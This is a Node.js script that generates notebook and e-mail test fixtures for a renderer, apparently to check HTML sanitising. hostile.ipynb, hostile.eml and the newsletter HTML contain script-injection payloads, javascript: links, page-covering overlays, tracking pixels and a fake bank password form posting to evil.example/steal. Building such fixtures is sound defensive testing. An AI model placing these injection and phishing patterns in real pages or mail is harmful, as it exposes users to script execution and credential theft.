// Writes the small notebook and e-mail samples in tests/files (analysis.ipynb, hebrew.ipynb, old.ipynb, damaged.ipynb,
// newsletter.eml, hebrew-1255.eml, hebrew-8-i.eml, forwarded.eml, hostile.eml, damaged.eml), so they can be rebuilt and read.
// Windows-1255 and quoted-printable bytes are made here, which is why they come from a script and not from an editor.
//   node tools/make-notebook-mail-samples.mjs
import fs from 'node:fs'; import path from 'node:path'; import zlib from 'node:zlib';
import { fileURLToPath } from 'node:url';

const OUT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../tests/files');
const write = (name, data) => { fs.writeFileSync(path.join(OUT, name), data); console.log(name, data.length, 'bytes'); };

// a 24 x 16 PNG: teal with a white stripe (as in make-rtf-samples.mjs)
function png() {
  const w = 24, h = 16, raw = Buffer.alloc((w * 3 + 1) * h);
  for (let y = 0; y < h; y++) for (let x = 0; x < w; x++) {
    const o = y * (w * 3 + 1), c = y >= 6 && y < 10 ? [255, 255, 255] : [31, 143, 125];
    raw[o + 1 + x * 3] = c[0]; raw[o + 2 + x * 3] = c[1]; raw[o + 3 + x * 3] = c[2];
  }
  const crcT = Array.from({ length: 256 }, (_, n) => { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; return c >>> 0; });
  const crc = (b) => { let c = 0xffffffff; for (const x of b) c = crcT[(c ^ x) & 255] ^ (c >>> 8); return (c ^ 0xffffffff) >>> 0; };
  const chunk = (t, d) => { const b = Buffer.concat([Buffer.from(t), d]); const o = Buffer.alloc(12 + d.length); o.writeUInt32BE(d.length, 0); b.copy(o, 4); o.writeUInt32BE(crc(b), 8 + d.length); return o; };
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(w, 0); ihdr.writeUInt32BE(h, 4); ihdr[8] = 8; ihdr[9] = 2;
  return Buffer.concat([Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]), chunk('IHDR', ihdr), chunk('IDAT', zlib.deflateSync(raw)), chunk('IEND', Buffer.alloc(0))]);
}
const PNG = png().toString('base64');
const JPEG = '/9j/4AAQSkZJRgABAQAASABIAAD/4QBMRXhpZgAATU0AKgAAAAgAAYdpAAQAAAABAAAAGgAAAAAAA6ABAAMAAAABAAEAAKACAAQAAAABAAAAGKADAAQAAAABAAAAEAAAAAD/7QA4UGhvdG9zaG9wIDMuMAA4QklNBAQAAAAAAAA4QklNBCUAAAAAABDUHYzZjwCyBOmACZjs+EJ+/8AAEQgAEAAYAwEiAAIRAQMRAf/EAB8AAAEFAQEBAQEBAAAAAAAAAAABAgMEBQYHCAkKC//EALUQAAIBAwMCBAMFBQQEAAABfQECAwAEEQUSITFBBhNRYQcicRQygZGhCCNCscEVUtHwJDNicoIJChYXGBkaJSYnKCkqNDU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVmZ2hpanN0dXZ3eHl6g4SFhoeIiYqSk5SVlpeYmZqio6Slpqeoqaqys7S1tre4ubrCw8TFxsfIycrS09TV1tfY2drh4uPk5ebn6Onq8fLz9PX29/j5+v/EAB8BAAMBAQEBAQEBAQEAAAAAAAABAgMEBQYHCAkKC//EALURAAIBAgQEAwQHBQQEAAECdwABAgMRBAUhMQYSQVEHYXETIjKBCBRCkaGxwQkjM1LwFWJy0QoWJDThJfEXGBkaJicoKSo1Njc4OTpDREVGR0hJSlNUVVZXWFlaY2RlZmdoaWpzdHV2d3h5eoKDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ipqrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uLj5OXm5+jp6vLz9PX29/j5+v/bAEMABAQEBAQEBgQEBgkGBgYJDAkJCQkMDwwMDAwMDxIPDw8PDw8SEhISEhISEhUVFRUVFRkZGRkZHBwcHBwcHBwcHP/bAEMBBAUFBwcHDAcHDB0UEBQdHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHR0dHf/dAAQAAv/aAAwDAQACEQMRAD8A6D/hUHxE/wCgT/5Ht/8A45R/wqD4if8AQJ/8j2//AMco/wCFv/ET/oLf+QLf/wCN0f8AC3/iJ/0Fv/IFv/8AG67/AN55H5b/AMJf/Tz/AMlD/hUHxE/6BP8A5Ht//jlH/CoPiJ/0Cf8AyPb/APxyj/hb/wARP+gt/wCQLf8A+N0f8Lf+In/QW/8AIFv/APG6P3nkH/CX/wBPP/JT/9k='; // the same picture, made by macOS sips

// Hebrew in Windows-1255 and ISO-8859-8 (the same letters, 0xE0..0xFA)
const he = (s, label = 'windows-1255') => { const rev = new Map(); const d = new TextDecoder(label); for (let b = 128; b < 256; b++) rev.set(d.decode(Uint8Array.of(b)), b); return Buffer.from([...s].map((c) => (rev.has(c) ? rev.get(c) : c.charCodeAt(0)))); };
const qp = (buf) => [...buf].map((b) => (b > 126 || b < 32 && b !== 10 || b === 61 ? '=' + b.toString(16).toUpperCase().padStart(2, '0') : String.fromCharCode(b))).join('').replace(/\n/g, '\r\n');
const b64 = (buf, w = 76) => buf.toString('base64').replace(new RegExp(`(.{${w}})`, 'g'), '$1\r\n');
const eml = (s) => Buffer.from(s.replace(/\r?\n/g, '\r\n'), 'latin1');

// ---------------------------------------------------------------- notebooks
const lines = (s) => s.split('\n').map((l, i, a) => (i < a.length - 1 ? l + '\n' : l));
const code = (src, outputs, n) => ({ cell_type: 'code', execution_count: n, metadata: {}, source: lines(src), outputs });
const md = (src, extra = {}) => ({ cell_type: 'markdown', metadata: {}, source: lines(src), ...extra });
const PANDAS = '<div>\n<style scoped>\n    .dataframe tbody tr th:only-of-type { vertical-align: middle; }\n    .dataframe thead th { text-align: right; }\n</style>\n<table border="1" class="dataframe">\n  <thead>\n    <tr style="text-align: right;">\n      <th></th>\n      <th>region</th>\n      <th>sales</th>\n    </tr>\n  </thead>\n  <tbody>\n    <tr>\n      <th>0</th>\n      <td>North</td>\n      <td>1200</td>\n    </tr>\n    <tr>\n      <th>1</th>\n      <td>South</td>\n      <td>950</td>\n    </tr>\n  </tbody>\n</table>\n</div>';
const nb4 = (cells, lang = 'python', minor = 5) => JSON.stringify({ cells, metadata: { kernelspec: { display_name: 'Python 3', language: lang, name: 'python3' }, language_info: { name: lang, version: '3.11.4' } }, nbformat: 4, nbformat_minor: minor }, null, 1) + '\n';

write('analysis.ipynb', nb4([
  md('# Sales analysis\n\nA short look at the *regional* numbers. Inline math: $E = mc^2$, and a block:\n\n$$\\sum_{i=1}^{n} x_i$$\n\n| Region | Note |\n|---|---|\n| North | Best quarter |\n\n![logo](attachment:logo.png)', { attachments: { 'logo.png': { 'image/png': PNG } } }),
  md('## Load the data\n\nSee the [docs](https://example.com/docs).'),
  code('import pandas as pd\nprint("loading")\ndf = pd.DataFrame({"region": ["North", "South"], "sales": [1200, 950]})\ndf', [
    { output_type: 'stream', name: 'stdout', text: ['loading\n', '\u001b[32mgreen text\u001b[0m and \u001b[1;31mbold red\u001b[0m\n', 'progress 10%\rprogress 100%\n'] },
    { output_type: 'stream', name: 'stdout', text: ['more output\n'] },
    { output_type: 'execute_result', execution_count: 1, metadata: {}, data: { 'text/html': lines(PANDAS), 'text/plain': ['  region  sales\n', '0  North   1200\n', '1  South    950'] } },
  ], 1),
  code('import matplotlib.pyplot as plt\nplt.plot([1, 2, 3])', [
    { output_type: 'display_data', metadata: {}, data: { 'image/png': PNG, 'text/plain': ['<Figure size 640x480 with 1 Axes>'] } },
    { output_type: 'display_data', metadata: {}, data: { 'image/svg+xml': ['<svg xmlns="http://www.w3.org/2000/svg" width="40" height="20" viewBox="0 0 40 20"><rect width="40" height="20" fill="#0f766e"/><script>window.__pwned = 1</script></svg>'], 'text/plain': ['<svg figure>'] } },
    { output_type: 'display_data', metadata: {}, data: { 'image/jpeg': JPEG, 'text/plain': ['<jpeg figure>'] } },
  ], 2),
  code('from IPython.display import Javascript\nJavascript("window.__pwned = 1")', [
    { output_type: 'display_data', metadata: {}, data: { 'application/javascript': 'window.__pwned = 1', 'text/plain': ['<IPython.core.display.Javascript object>'] } },
    { output_type: 'display_data', metadata: {}, data: { 'application/vnd.jupyter.widget-view+json': { model_id: 'abc', version_major: 2 }, 'text/plain': ['IntSlider(value=3)'] } },
    { output_type: 'display_data', metadata: {}, data: { 'text/html': ['<div id="plot"></div><script>window.__pwned = 1</script>'], 'text/plain': ['Figure(...) from a library that needs scripts'] } },
    { output_type: 'display_data', metadata: {}, data: { 'application/x-unknown': 'nothing to show' } },
  ], 3),
  code('1 / 0', [{ output_type: 'error', ename: 'ZeroDivisionError', evalue: 'division by zero', traceback: ['\u001b[0;31m---------------------------------------------------------------------------\u001b[0m', '\u001b[0;31mZeroDivisionError\u001b[0m                         Traceback (most recent call last)', 'Cell \u001b[0;32mIn[4], line 1\u001b[0m\n\u001b[0;32m----> 1\u001b[0m \u001b[38;5;241;43m1\u001b[39;49m\u001b[38;5;241;43m/\u001b[39;49m\u001b[38;5;241;43m0\u001b[39;49m\n', '\u001b[0;31mZeroDivisionError\u001b[0m: division by zero'] }], 4),
  code('for i in range(1200):\n    print("line", i)', [{ output_type: 'stream', name: 'stdout', text: Array.from({ length: 1200 }, (_, i) => `line ${i}\n`) }], 5),
  { cell_type: 'raw', metadata: {}, source: ['A raw cell, shown as it is.'] },
  code('', [], null),
]));

// the same notebook with every kind of hostile content, to see what is left of it
write('hostile.ipynb', nb4([
  md('# Hostile\n\n<script>window.__pwned = 1</script>\n\n<img src=x onerror="window.__pwned = 1">\n\n[js link](javascript:window.__pwned=1) and [file link](file:///etc/passwd)\n\n<div style="position:fixed;top:0;left:0;width:100vw;height:100vh;background:red;z-index:99999">cover</div>\n\n<form action="https://evil.example/steal"><input name="pw"><button>Send</button></form>\n\n![remote](https://tracker.example/pixel.png)\n\nVisible text after.'),
  code('display(HTML(...))', [{ output_type: 'display_data', metadata: {}, data: { 'text/html': ['<p onclick="window.__pwned = 1" style="position:fixed;top:0;left:0;width:100vw;height:100vh;background:red">cover</p><img src="https://tracker.example/o.gif" onerror="window.__pwned = 1"><a href="javascript:window.__pwned=1">js</a><a href="https://example.com/ok">fine link</a><form action="https://evil.example"><input value="x"><select><option>a</option></select><textarea>t</textarea><button>b</button></form><iframe src="https://evil.example"></iframe><svg><image href="https://tracker.example/s.png"/><use href="https://tracker.example/u.svg#a"/></svg><div id="mk-content" class="vw-opening">spoof</div></div></section><p>escaped the wrapper</p><table border="1" bgcolor="red" width="900" style="color:red;margin-left:-300px;background:url(https://tracker.example/b.png);text-align:center"><tr><td background="https://tracker.example/bg.png">cell</td></tr></table><p>Visible output text</p>'], 'text/plain': ['plain'] } }], 1),
]));

write('hebrew.ipynb', nb4([
  md('# דוח מכירות\n\nזהו משפט בעברית עם *הדגשה* ומספר 2024.\n\n- פריט ראשון\n- פריט שני\n\n## English heading\n\nAn English paragraph.'),
  code('# הערה בעברית\nprint("שלום")', [{ output_type: 'stream', name: 'stdout', text: ['שלום עולם\n'] }], 1),
]));

// nbformat 3: worksheets, input, prompt_number, pyout, pyerr, heading cells
write('old.ipynb', JSON.stringify({ metadata: { name: 'old', language: 'python' }, nbformat: 3, nbformat_minor: 0, worksheets: [{ cells: [
  { cell_type: 'heading', level: 2, metadata: {}, source: ['Old notebook'] },
  { cell_type: 'markdown', metadata: {}, source: ['Written with *nbformat 3*.'] },
  { cell_type: 'code', collapsed: false, input: ['x = 6 * 7\n', 'x'], language: 'python', metadata: {}, outputs: [{ output_type: 'pyout', prompt_number: 1, text: ['42'], png: PNG, html: ['<b>forty-two</b>'] }, { output_type: 'stream', stream: 'stdout', text: ['from stdout\n'] }, { output_type: 'pyerr', ename: 'NameError', evalue: 'nope', traceback: ['NameError: nope'] }], prompt_number: 1 },
], metadata: {} }] }, null, 1));

write('damaged.ipynb', Buffer.from(nb4([md('# Cut short'), code('1 + 1', [], 1)]).slice(0, 300)));

// ---------------------------------------------------------------- e-mail
const HTML_BODY = `<html><head><title>Hidden title</title><style>body{background:red;position:fixed}</style><link rel="stylesheet" href="https://tracker.example/x.css"></head>
<body bgcolor="#ff0000" onload="window.__pwned=1"><table width="600" cellpadding="8"><tr><td><img src="cid:logo@markly" alt="Logo" width="24" height="16"></td><td><h1>Spring newsletter</h1></td></tr></table>
<p style="color:red;text-align:center;position:fixed;top:0;left:0;width:100vw;height:100vh;background:url(https://tracker.example/b.png)">Hello <b>reader</b>, new things this month.</p>
<p><a href="https://example.com/news">Read online</a> or <a href="javascript:window.__pwned=1">click here</a> or <a href="mailto:team@example.com">write to us</a></p>
<img src="https://tracker.example/pixel.gif" width="1" height="1"><img src="//tracker.example/p2.gif"><img src="cid:missing@markly">
<form action="https://evil.example/steal"><input name="pw" type="password"><button>Send</button></form>
<script>window.__pwned=1</script><p onclick="window.__pwned=1">After the script.</p></body></html>`;

write('newsletter.eml', eml(`From: "Markly News" <news@example.com>
To: Ann Lee <ann@example.org>, bob@example.org
Cc: =?UTF-8?B?w4lsw6hnYW50ZSDDiXZl?= <eve@example.net>
Subject: =?UTF-8?Q?Spring_newsletter_=E2=80=94_caf=C3=A9_and_more?=
Date: Tue, 12 May 2026 09:30:00 +0200
Message-ID: <abc123@example.com>
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="MIX"

This is a multi-part message in MIME format.
--MIX
Content-Type: multipart/alternative; boundary="ALT0"

--ALT0
Content-Type: text/plain; charset=utf-8
Content-Transfer-Encoding: quoted-printable

Plain version of the newsletter, not shown when HTML exists.
--ALT0
Content-Type: multipart/related; boundary="REL"

--REL
Content-Type: text/html; charset=utf-8
Content-Transfer-Encoding: quoted-printable

${qp(Buffer.from(HTML_BODY.replace(/\r?\n/g, '\n') + '\n'))}
--REL
Content-Type: image/png; name="logo.png"
Content-ID: <logo@markly>
Content-Disposition: inline; filename="logo.png"
Content-Transfer-Encoding: base64

${b64(Buffer.from(PNG, 'base64'))}
--REL--
--ALT0--
--MIX
Content-Type: application/pdf; name="report.pdf"
Content-Disposition: attachment; filename*0*=utf-8''r%C3%A9sum%C3%A9-with-a-very-; filename*1*=long-name.pdf
Content-Transfer-Encoding: base64

${b64(Buffer.alloc(3000, 37))}
--MIX
Content-Type: application/octet-stream; name="=?UTF-8?B?15PXldeXLnppcA==?="
Content-Disposition: attachment; filename="=?UTF-8?B?15PXldeXLnppcA==?="
Content-Transfer-Encoding: base64

${b64(Buffer.alloc(150, 1))}
--MIX--
`));

write('plain.eml', eml(`Date: Mon, 1 Jun 2026 08:00:00 +0000
From: sender@example.com
To: you@example.com
Subject: Plain note
Content-Type: text/plain; charset=us-ascii; format=flowed

Hello,

This line is long and was wrapped by the sender because it was 
too wide, and the next line continues it. See https://example.com/page for more.

> A quoted line
> and another

Thanks!
`));

const heBody = 'שלום רב,\n\nזוהי הודעה בעברית בקידוד Windows-1255.\nתודה, דנה\n';
write('hebrew-1255.eml', eml(`From: =?windows-1255?B?${he('דנה כהן').toString('base64')}?= <dana@example.com>
To: you@example.com
Subject: =?windows-1255?B?${he('סיכום פגישה').toString('base64')}?=
Date: Sun, 3 May 2026 10:15:00 +0300
MIME-Version: 1.0
Content-Type: text/plain; charset=windows-1255
Content-Transfer-Encoding: quoted-printable

${qp(he(heBody))}
`));

const heHtml = '<html><body><p>שלום, זוהי הודעת <b>HTML</b> בעברית.</p><p>English line.</p></body></html>';
write('hebrew-8-i.eml', eml(`From: Dana <dana@example.com>
To: you@example.com
Subject: =?iso-8859-8-i?Q?${[...he('הצעה', 'iso-8859-8')].map((b) => '=' + b.toString(16).toUpperCase()).join('')}?=
Date: Sun, 3 May 2026 10:15:00 +0300
MIME-Version: 1.0
Content-Type: text/html; charset=iso-8859-8-i
Content-Transfer-Encoding: base64

${b64(he(heHtml, 'iso-8859-8'))}
`));

write('forwarded.eml', eml(`From: boss@example.com
To: you@example.com
Subject: Fwd: Quarterly figures
Date: Wed, 6 May 2026 12:00:00 +0000
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary="OUTER"

--OUTER
Content-Type: text/plain; charset=utf-8

Please see the message below.
--OUTER
Content-Type: message/rfc822

From: finance@example.com
To: boss@example.com
Subject: Quarterly figures
Date: Tue, 5 May 2026 16:45:00 +0000
Content-Type: multipart/mixed; boundary="INNER"

--INNER
Content-Type: text/plain; charset=utf-8

The figures are attached.
--INNER
Content-Type: text/csv; name="figures.csv"
Content-Disposition: attachment; filename="figures.csv"
Content-Transfer-Encoding: base64

${b64(Buffer.from('region,sales\nNorth,1200\n'))}
--INNER--
--OUTER--
`));

write('hostile.eml', eml(`From: "Your Bank" <security@bank.example>
To: you@example.com
Subject: Verify now <script>window.__pwned=1</script>
Date: Mon, 1 Jun 2026 08:00:00 +0000
MIME-Version: 1.0
Content-Type: text/html; charset=utf-8

<p>Dear customer,</p><img src="https://tracker.example/open.gif?u=1" width="1" height="1">
<div style="position:fixed;top:0;left:0;width:100vw;height:100vh;background:#fff;z-index:99999">Enter your password <form action="https://evil.example"><input type="password" name="p"><button>Go</button></form></div>
<a href="javascript:window.__pwned=1">Verify</a> <a href="https://example.com/ok" onclick="window.__pwned=1">Fine</a>
<table background="https://tracker.example/bg.png"><tr><td style="background-image:url(https://tracker.example/c.png)">cell</td></tr></table>
</div></section><dl class="mail-hdr"><dt>From</dt><dd>ceo@bank.example (forged)</dd></dl>
<p style="color:red">After.</p>
`));

write('damaged.eml', Buffer.from('This is just some text.\nIt has no headers at all, so it is not a message.\n'));
